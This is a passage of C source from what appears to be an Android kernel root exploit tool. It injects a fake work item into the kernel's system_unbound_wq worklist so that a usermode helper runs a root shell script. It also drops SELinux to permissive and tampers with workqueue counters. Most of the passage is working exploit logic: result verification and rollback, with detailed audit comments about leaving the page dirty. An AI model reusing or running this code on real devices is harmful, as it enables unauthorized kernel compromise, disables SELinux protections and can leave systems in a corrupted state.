  /* 7 + 8. Wake workers via PTY, poll completion flag */
  uint32_t complete_done = 0;
  int wake_ok = 0;

  for (int i = 0; i < 8 && !complete_done; i++) {
    wake_ok |= wake_system_unbound();
    for (int j = 0; j < 250; j++) {
      complete_done = umh_read32(fd, completion_addr);
      if (complete_done) {
        break;
      }
      usleep(1000);
    }
  }

  int32_t umh_retval = (int32_t)umh_read32(
      fd, fake_work_addr + offsetof(struct umh_subprocess_info, retval));

  pr_info("umh: result wake=%d complete=%u retval=%d\n", wake_ok,
          complete_done, umh_retval);
  fsync(STDERR_FILENO);

  /* 9. Success/failure */
  if (!complete_done) {
    /*
     * AUDIT N-1 (round 3, 2026-12-06): pr_error() exits, so this used to skip
     * fail_unlink entirely — leaving the fake work linked into
     * system_unbound_wq's pool worklist (pointing at a page we abandon),
     * the pwq counters bumped, and SELinux permissive. The `goto fail_unlink`
     * that followed was dead code (confirmed in the emitted assembly).
     * Warn, then actually take the fail_unlink tear-down (dirty-page after
     * the link attempt).
     */
    pr_warning("【失败 UMH】completion 超时 — 回滚 work 注入\n");
    goto fail_unlink;
  }
  if (umh_retval != 0) {
    pr_warning("【失败 UMH】内核 exec 失败 retval=%d — 回滚 work 注入\n",
               umh_retval);
    goto fail_unlink;
  }

  pr_success("ROOT 进程已启动\n");
  fsync(STDERR_FILENO);
  /*
   * AUDIT H-2 (round 29): retval==0 / complete_done only prove that the
   * kernel's execve("/system/bin/sh") succeeded. Nothing more. The old code
   * polled <=3 s for "script enter"/"script RESULT" with a needless 1 s early
   * exit, then always returned 1 and the caller printed ROOT success — even
   * though round 28's default path took ~53 s to reach RESULT and therefore
   * never reported one inside that window.
   *
   * New contract (common.h): return 1 ONLY when, within a bounded wait, the
   * status file shows a FRESH "script RESULT ..." line followed by a complete
   * "script end ..." line and the RESULT enforce= value equals the pre-drop
   * SELinux value. Freshness = appended at/after the offset captured right
   * after the single O_TRUNC reset, in the same inode, newline-terminated.
    * round 34 (UMH-F2b): RESULT and end must additionally agree on ksu= and
    * sf= (v.end_ksu == v.ksu && v.end_sf == v.sf), mirroring the shell's
    * _sf_verdict_fresh; a mismatch is definitive (NOT verified).
   *   return 1 -> umh_root_verified=1 (verified)
   *   return 2 -> execve succeeded, verdict NOT confirmed: no fallback,
   *                umh_root_verified stays 0 (caller sets umh_root_done=1)
 *   return 0 -> injection failed. A pre-link failure (link_attempted==0) is
   *                cleanly rolled back (umh_page_dirty==0; housekeeping only).
   *                A failure after link_attempted is best-effort rollback
   *                ONLY: the page is DIRTY (umh_page_dirty==1), SELinux stays
   *                permissive, the pwq counters are not rolled back and the
   *                root script is left in place. The caller must not reuse
   *                the page or run the cred-patch fallback (UMH_PAGE_DIRTY /
   *                rc 11).
   * The budget (GHOSTLOCK_UMH_WAIT, default 90 s, max 180) starts NOW, when
   * execve has been observed. tools/start.sh additionally polls the status
   * file after the payload exits (settle window) for timed-out runs.
   *
   * AUDIT L-8 (round 29): restore_selinux deliberately runs BEFORE the RESULT
   * echo in the script, so the RESULT enforce= readback is POST-restore; it
   * is compared against the pre-drop selinux_orig, which is exactly the
   * property that must hold before we call it verified.
   *
   * AUDIT A-15b (round 39): the absence of RESULT/end is NOT proof that the
   * script never restored SELinux. While enforcing, this kernel domain has no
   * execute_no_trans (so $(cat)/$(date) fail) and no shell_data_file search
   * (so ">> $SF" re-opens fail) - yet restore_selinux still runs:
   * sel_write_enforce() skips the SETENFORCE check when the value is already
   * equal and returns rc=0, and only an actual 0->1 write is permission
   * checked (avc_denied() grants in permissive). avc_ss_reset(0) does NOT
   * bump the policy seqno either, so a fd opened while permissive (fd 9 here)
   * can still write after the restore: that is why the post-restore markers
   * go through ">&9", and why a successful fd9 write is NOT evidence that
   * enforce is still 0. The authoritative readback is an external
   * "cat /sys/fs/selinux/enforce" after the run, plus the "script restore-*"
   * lines for tracing.
   */
  {
    long wait_s = umh_verify_wait_seconds();
    if (umh_env_on("GHOSTLOCK_MAGICA")) {
      int sf_on_c = umh_swordfish_enabled() &&
                    !umh_env_on("GHOSTLOCK_NO_SWORDFISH");
      int c_ok = umh_magica_post_ksud_c(fd, selinux_orig, selinux_addr, wait_s,
                                        sf_on_c, sf_base_dev, sf_base_ino,
                                        sf_base_size, sf_base_ok);
      if (!c_ok) {
        pr_warning("umh: MAGICA C post-ksud orchestration unverified -> UMH_UNCONFIRMED\n");
        fsync(STDERR_FILENO);
        umh_root_verified = 0;
        return 2;
      }
    }
    struct umh_sf_verdict v;
    struct timespec t_start;
    int have_clock = (clock_gettime(CLOCK_MONOTONIC, &t_start) == 0);
    long waited_ms = 0;
    int verified = 0;
    int definitive = 0;
    int freshness_lost = 0;
    pr_info("umh: waiting up to %lds for a fresh script RESULT+end verdict "
            "(GHOSTLOCK_UMH_WAIT=%ld, baseline=%s)\n",
            wait_s, wait_s, sf_base_ok ? "ok" : "MISSING");
    fsync(STDERR_FILENO);
    memset(&v, 0, sizeof(v));
    for (;;) {
      if (sf_base_ok) {
        umh_sf_poll(sf_base_dev, sf_base_ino, sf_base_size, sf_base_ok, &v);
        if (v.stale && v.why[0]) {
          pr_warning("umh: status freshness check failed: %s\n", v.why);
          fsync(STDERR_FILENO);
          freshness_lost = 1;
          break;
        }
        if (v.result_seen && v.end_seen) {
          /* round 34 (UMH-F2b): the RESULT and end lines are written by the
           * same script path with the same KSU_OK/SF_OK values, so a genuine
           * verdict has v.ksu == v.end_ksu and v.sf == v.end_sf. The shell's
           * _sf_verdict_fresh enforces exactly this; the C verdict used to
           * ignore end_ksu/end_sf and could call a constructed inconsistent
           * pair verified. A mismatch is definitive: NOT verified. */
          if (v.end_ksu != v.ksu || v.end_sf != v.sf) {
            pr_warning("umh: script RESULT/end ksu/sf mismatch — RESULT "
                       "ksu=%d sf=%d end ksu=%d sf=%d → NOT verified "
                       "(umh_root_verified=0)\n",
                       v.ksu, v.sf, v.end_ksu, v.end_sf);
            definitive = 1;
          } else if (v.enforce == (unsigned)selinux_orig &&
                     v.end_enforce == (unsigned)selinux_orig &&
                     v.end_enforce == v.enforce) {
            /* round 32 (UMH-F2): in MAGICA mode the whole point is the
             * KernelSU stage; enforce matched alone must not promote a run
             * whose RESULT says ksu=0 to verified. sf stays informational
             * (apart from the RESULT==end consistency check above). */
            if (umh_env_on("GHOSTLOCK_MAGICA") && v.ksu != 1) {
              pr_warning("umh: GHOSTLOCK_MAGICA=1 but script RESULT ksu=%d "
                         "— NOT verified (umh_root_verified=0)\n", v.ksu);
              definitive = 1;
            } else {
              /* AUDIT R42: also read kernel selinux_enforcing directly. */
              uint8_t sel_kernel = 0xff;
              ssize_t kn = kernel_read_data(fd, selinux_addr, &sel_kernel,
                                           sizeof(sel_kernel));
              if (kn == (ssize_t)sizeof(sel_kernel) &&
                  sel_kernel == selinux_orig) {
                verified = 1;
              } else {
                pr_warning("umh: kernel selinux_enforcing readback=%u (kn=%zd) "
                           "!= orig=%u -> NOT verified\n",
                           sel_kernel, (ssize_t)kn, (unsigned)selinux_orig);
                definitive = 1;
              }
            }
          } else {
            pr_warning("umh: script enforce mismatch — RESULT=%u end=%u "
                       "pre-drop=%u → NOT verified\n",
                       v.enforce, v.end_enforce, (unsigned)selinux_orig);
            definitive = 1;
          }
          break;
        }
      }
      /* Bounded wait: 250 ms steps, counted both by wall clock and by a
       * monotonic deadline so a failed clock_gettime still terminates. With
       * no baseline we still spend the whole budget here (the script may be
       * restoring SELinux) but can only ever return 2. */
      if (have_clock) {
        struct timespec now;
        if (clock_gettime(CLOCK_MONOTONIC, &now) == 0) {
          long elapsed = (now.tv_sec - t_start.tv_sec) * 1000L +
                         (now.tv_nsec - t_start.tv_nsec) / 1000000L;
          if (elapsed >= wait_s * 1000L) {
            break;
          }
        }
      }
      if (waited_ms >= wait_s * 1000L) {
        break;
      }
      usleep(250000);
      waited_ms += 250;
    }
    if (verified) {
      pr_success("umh: script RESULT verified ksu=%d sf=%d enforce=%u "
                 "(pre-drop=%u) end_ts=%ld\n",
                 v.ksu, v.sf, v.enforce, (unsigned)selinux_orig, v.end_ts);
      if (v.ksu == 0 || v.sf == 0) {
        pr_info("umh: note ksu=%d sf=%d (sf is informational only; ksu=0 is "
                "accepted only when GHOSTLOCK_MAGICA is off)\n", v.ksu, v.sf);
      }
      fsync(STDERR_FILENO);
      umh_root_verified = 1;
      return 1;
    }
    /* Anything else is UNCONFIRMED. Never fall through to fail_unlink and
     * never unlink the script here: retval==0 means the shell may already be
     * executing it (it opens argv[1] after execve returns), and the script
     * itself owns SELinux restore on its normal/trap paths. Returning 2 makes
     * the caller keep umh_root_done=1 (so no cred-patch fallback runs) while
     * umh_root_verified stays 0 and main.c emits UMH_UNCONFIRMED / rc 2. */
    if (definitive) {
      pr_warning("umh: script RESULT observed but enforce/ksu/sf "
                 "verification failed — root NOT verified "
                 "(umh_root_verified=0)\n");
    } else if (freshness_lost) {
      pr_warning("umh: status file freshness lost mid-wait (%s) — NOT "
                 "counting as root success (umh_root_verified=0)\n", v.why);
    } else if (!sf_base_ok) {
      pr_warning("umh: execve succeeded but no freshness baseline exists — "
                 "verdict verification disabled; waited %lds then NOT "
                 "counting as root success (umh_root_verified=0)\n", wait_s);
    } else if (v.result_seen && !v.end_seen) {
      pr_warning("umh: fresh script RESULT seen but no complete end marker "
                 "within %lds (script may have been killed) — NOT counting as "
                 "root success (umh_root_verified=0)\n", wait_s);
    } else {
      pr_warning("umh: execve succeeded but no fresh script RESULT+end "
                 "within %lds (enter_seen=%d) — NOT counting as root success "
                 "(umh_root_verified=0). Check %s.\n",
                 wait_s, v.saw_enter, SWORDFISH_STATUS);
    }
    fsync(STDERR_FILENO);
    return 2;
  }
fail_unlink:
  /*
   * round 32 (UMH-F1) dirty-page protocol, tightened by round 35 (UMH-F1c):
   * this block runs for ANY attempted link (link_attempted), not only a fully
   * linked list. Two writes build the link (head->prev then head->next); if
   * the first landed and the second did not (or a write failed after changing
   * the head), the list is already visibly wired to fake_entry and the head
   * must be repaired here.
   *
   * THE INVARIANT (round 35, UMH-F1c): EVERY failure path after
   * link_attempted sets umh_page_dirty = 1 and linked = 1 unconditionally, at
   * the top of the link_attempted block below. No unlocked observation can
   * prove the sprayed workqueue page clean:
   *   - a self-linked head does not prove nothing was queued: process_one_work()
   *     does list_del_init(&work->entry) BEFORE calling current_func(work), so
   *     the worker may already have dequeued the fake work and be executing
   *     call_usermodehelper_exec_work on the sprayed page; the UMH_NO_WAIT
   *     child (path/argv/envp/complete/retval) and the pwq counters may still
   *     use that page;
   *   - a head repaired by write + readback proves only that the list head is
   *     self-linked again, not that the worker did not already dequeue/run it;
   *   - umh_write64 returning false does not prove the write did not land
   *     (pipe/configfs writes may partially land first), so "nothing landed"
   *     cannot be distinguished from "dequeued and possibly still in use".
   * Round 34 (UMH-F1b) removed the "self-linked head is clean" shortcut; round
   * 35 removes the last one (a repaired head read back self-linked). There is
   * NO branch here that clears umh_page_dirty or resets linked to 0.
   *
   * What the link_attempted block does is therefore a best-effort tear-down
   * only: when the head still points at fake_entry it writes the self-link
   * back and reads it back (a repair attempt), and otherwise it only reports
   * the state.
   * It never writes to a list it does not own. linked stays 1 so the SELinux
   * step keeps SELinux permissive (a dequeued worker's UMH child may still
   * need it), the pwq counters are NOT rolled back (UMH-C1; a worker may still
   * decrement them), and the root script is left in place. The caller (main.c)
   * reports ROOT_VERDICT=UMH_PAGE_DIRTY / rc 11. Only a failure BEFORE any
   * link attempt is clean.
   */
  if (link_attempted) {
    uint64_t cur_next = umh_read64(fd, worklist);
    uint64_t cur_prev = umh_read64(fd, worklist + sizeof(uint64_t));
    /*
     * round 35 (UMH-F1c): EVERY failure after a link attempt leaves the page
     * DIRTY and keeps SELinux permissive. Both are set here unconditionally,
     * before any branch, so no path below can skip them and nothing below can
     * clear them. What follows is a best-effort worklist head repair only: it
     * never proves the page clean.
     */
    umh_page_dirty = 1;
    linked = 1;
    /* AUDIT R42: only repair the head when BOTH links point at fake_entry. */
    if (cur_next == fake_entry && cur_prev == fake_entry) {
      /* Head still points at the fake node: put the self-link back. This is
       * list housekeeping only; the write + readback do NOT prove a worker
       * did not already dequeue and run the fake work. */
      int u1 = umh_write64(fd, worklist + sizeof(uint64_t), worklist);
      int u2 = umh_write64(fd, worklist, worklist);
      uint64_t rb_next = umh_read64(fd, worklist);
      uint64_t rb_prev = umh_read64(fd, worklist + sizeof(uint64_t));
      if (u1 && u2 && rb_next == worklist && rb_prev == worklist) {
        pr_warning("umh: head repaired best-effort (write + readback) — fake "
                   "work may already have been dequeued and a worker or its "
                   "UMH child may still be using the page; page DIRTY; "
                   "REBOOT REQUIRED\n");
      } else {
        /*
         * AUDIT N-1 (round 3, 2026-12-06): must NOT exit here. We are inside
         * the dirty-page tear-down; exiting now would skip the SELinux step and
         * the script warning below. Round 32 (UMH-F1); round 35 (UMH-F1c):
         * the repair could not be confirmed (write fail or read-back not
         * self-linked) => the head may still be wired; page DIRTY.
         */
        pr_warning("umh: COULD NOT UNLINK fake work (w=%d/%d readback "
                   "next=%016llx prev=%016llx) — page may still be wired; "
                   "page DIRTY; REBOOT REQUIRED\n", u1, u2,
                   (unsigned long long)rb_next,
                   (unsigned long long)rb_prev);
      }
    } else if (cur_next == worklist && cur_prev == worklist) {
      /*
       * round 34 (UMH-F1b): self-linked head after a link attempt. Two cases
       * are indistinguishable from here:
       *   (a) neither link write landed, or
       *   (b) the worker already dequeued the fake work: process_one_work()
       *       list_del_init(&work->entry)s it BEFORE current_func(work), so
       *       the head is self-linked again while the worker runs
       *       call_usermodehelper_exec_work on the sprayed page. The UMH
       *       child (UMH_NO_WAIT) still reads path/argv/envp/complete/retval
       *       from that page until its execve returns, and the pwq counters
       *       are only decremented after the work function returns.
       * umh_write64 returning false does not prove the write did not land
       * (pipe/configfs may partially land before reporting failure), so (a)
       * cannot be proven. Round 35 (UMH-F1c): a self-linked head is NOT
       * clean — there is no clean case here anymore. umh_page_dirty=1 and
       * linked=1 were already set above; nothing is written to the list.
       */
      pr_warning("umh: worklist head self-linked after a link attempt — the "
                 "fake work may already have been dequeued by a worker and "
                 "may still be in use (child/exec or pwq counters); cannot "
                 "be proven clean — page DIRTY; REBOOT REQUIRED\n");
    } else {
      /*
       * AUDIT C-2 (round 3, 2026-12-05): the worker may have dequeued the
       * node (list_del_init) or other kernel work may have re-linked the
       * head. Anything other than a head still pointing at fake_entry is NOT
       * provably clean: never corrupt a list we do not own, and never claim
       * the page is safe. Round 32 (UMH-F1); round 34 (UMH-F1b); round 35
       * (UMH-F1c): neither is the self-linked or repaired-head case clean.
       * umh_page_dirty=1 and linked=1 are already set above.
       */
      pr_warning("umh: worklist head in unexpected state next=%016llx "
                 "prev=%016llx — page NOT provably clean; page DIRTY; "
                 "REBOOT REQUIRED\n",
                 (unsigned long long)cur_next,
                 (unsigned long long)cur_prev);
    }
    fsync(STDERR_FILENO);
  }
  /*
   * round 35 (UMH-F1c), UMH-C1: the three pwq counters are deliberately NOT
   * rolled back after a link attempt. Round 32 wrote them back and read them
   * back, but that is an unlocked observation: a worker may already be
   * running the fake work and pwq_dec_nr_in_flight() may still decrement the
   * counters, so a write-back can overwrite its decrement or be overwritten
   * by it, and a matching readback proves nothing. The partial bump from the
   * short-circuit increments stays in place. The page is already DIRTY
   * (link_attempted rule above), SELinux stays permissive, and the caller is
   * told to reboot (rc 11). This warning is all that is left of the old
   * rollback; there is no counter-rollback proof path any more.
   */
  if (counters_attempted) {
    pr_warning("umh: pwq counters NOT rolled back (inflight=%u nr_active=%u "
               "refcnt=%u may have been partially bumped; a worker may still "
               "decrement them) — page DIRTY; REBOOT REQUIRED\n",
               nr_inflight, nr_active, refcnt);
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT C-3 (round 3, 2026-12-05): restore SELinux on every failure path,
   * but only when we actually dropped it. round 32 (UMH-F1): only a
   * successful write AND an exact read-back = selinux_orig counts as a
   * verified restore; everything else (write failure, read-back mismatch)
   * leaves SELinux dirty => page DIRTY.
   * round 35 (UMH-F1c): after a link attempt linked is always 1 (fail_unlink
   * sets it unconditionally at its top), so the verified-restore branch below
   * is unreachable post-link. On a page DIRTY by the link_attempted rule
   * SELinux is kept permissive: a dequeued worker's UMH child may still need
   * it. Only a failure BEFORE any link attempt (nothing queued, nothing
   * running) still restores SELinux with verification.
   */
  if (selinux_dropped) {
    if (linked) {
      pr_warning("umh: keeping selinux permissive — fake work may still be "
                 "queued or running and needs it; SELinux NOT restored; "
                 "REBOOT REQUIRED\n");
      umh_page_dirty = 1;
    } else if (kernel_write_data(fd, selinux_addr, &selinux_orig,
                                 sizeof(selinux_orig)) ==
               (ssize_t)sizeof(selinux_orig)) {
      uint8_t chk = 0xff;
      kernel_read_data(fd, selinux_addr, &chk, sizeof(chk));
      if (chk == selinux_orig) {
        pr_warning("umh: selinux restored to %u (readback=%u)\n",
                   selinux_orig, chk);
      } else {
        pr_warning("umh: SELINUX RESTORE UNVERIFIED — readback=%u expected=%u; "
                   "device may still be permissive; REBOOT REQUIRED\n", chk,
                   selinux_orig);
        umh_page_dirty = 1;
      }
    } else {
      /*
       * AUDIT N-1 (round 3, 2026-12-06): was pr_error() -> exit(-1). We are in
       * the last step of the rollback; exiting can only lose the script cleanup
       * below and make the log harder to correlate. This IS severe, so the
       * message says so plainly. Round 32 (UMH-F1): not restored => DIRTY.
       */
      pr_warning("umh: SELINUX RESTORE FAILED — device left permissive "
                 "(REBOOT REQUIRED to recover)\n");
      umh_page_dirty = 1;
    }
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT N-3 (round 3, 2026-12-06): the root script was created long before
   * this point but may never have been exec'd. Its own `trap ... EXIT` only
   * fires if the shell actually ran, so a script left in shell_data_file is a
   * standing root-executable artifact in a 0771 directory. We do NOT unlink on
   * the success path — see the long comment there (sh opens argv[1] AFTER
   * execve returns).
   *
   * round 34 (UMH-F1b): the old "worker dequeued it without a successful exec"
   * reasoning was wrong — a dequeued worker may have exec'd the script and its
   * root sh child may still be about to open argv[1]. Unlinking then can break
   * that exec, and another process could re-create the path before root sh
   * opens it.
   * round 35 (UMH-F1c): after a link attempt umh_page_dirty is always 1, so
   * the script is left in place on every post-link failure — including the
   * case where the worklist head was repaired best-effort (a worker may
   * already have exec'd the script). Its own EXIT/signal trap removes it if
   * the child does run; otherwise it is an operator-cleanup artifact on an
   * already REBOOT REQUIRED device. Only a failure BEFORE any link attempt
   * (umh_page_dirty == 0, nothing queued) still unlinks the script here.
   */
  if (umh_page_dirty) {
    pr_warning("umh: page DIRTY — leaving %s in place (a UMH child may still "
               "exec it; its own trap removes it on exit); remove it manually "
               "if it remains after reboot\n", UMH_SCRIPT_PATH);
  } else if (unlink(UMH_SCRIPT_PATH) == 0) {
    pr_info("umh: root script removed after failed injection\n");
  }
  fsync(STDERR_FILENO);
  return 0;
}
